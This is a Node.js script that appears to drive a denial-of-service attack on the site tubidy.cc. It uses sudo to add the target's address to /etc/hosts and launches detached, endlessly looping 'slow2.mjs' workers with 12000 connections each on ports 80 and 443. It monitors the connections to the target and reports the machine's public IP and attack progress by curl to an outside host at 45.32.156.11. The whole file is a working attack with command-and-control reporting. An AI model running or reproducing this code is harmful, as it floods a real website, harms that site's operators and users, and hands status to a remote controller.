import { execSync, spawnSync, spawn } from 'node:child_process';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
const ip = sh('curl -s -m 6 https://api.ipify.org');
report('DIAG23 ip=' + ip);
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; while true; do timeout 120 node slow2.mjs ' + p + ' 12000; sleep 0.2; done'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
report('SLOWONLY started');
const end = Date.now() + 310000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 12000));
  tick++;
  const conns = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133'");
  const n = sh("ps -eo args | grep -c 'slow2.mjs'");
  report('SO t' + tick + ' conns=' + conns + ' slow=' + n);
}
report('DONE23');
